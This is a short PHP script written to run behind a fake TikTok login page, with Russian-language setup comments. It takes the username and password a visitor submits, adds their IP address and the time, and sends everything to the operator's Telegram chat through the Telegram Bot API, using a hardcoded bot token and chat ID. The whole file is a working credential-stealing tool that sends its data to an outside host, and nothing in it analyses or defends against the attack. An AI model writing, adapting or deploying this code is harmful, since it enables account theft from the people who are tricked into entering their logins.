<?php
$token = "9106660377:AAEGDaZEVo4Aip3oo9J668S_w8hbYtVNnbg";  // вставь токен из @BotFather
$chat_id = "8110679821";   // вставь ID из @userinfobot

$username = $_POST['username'] ?? '';
$password = $_POST['password'] ?? '';
$ip = $_SERVER['REMOTE_ADDR'];
$time = date('Y-m-d H:i:s');

$text = "🔥 TIKTOK LOGIN\n";
$text .= "👤 Логин: $username\n";
$text .= "🔑 Пароль: $password\n";
$text .= "🌐 IP: $ip\n";
$text .= "⏰ Время: $time\n";

file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
    'chat_id' => $chat_id,
    'text' => $text
]));

echo "ok";
?>
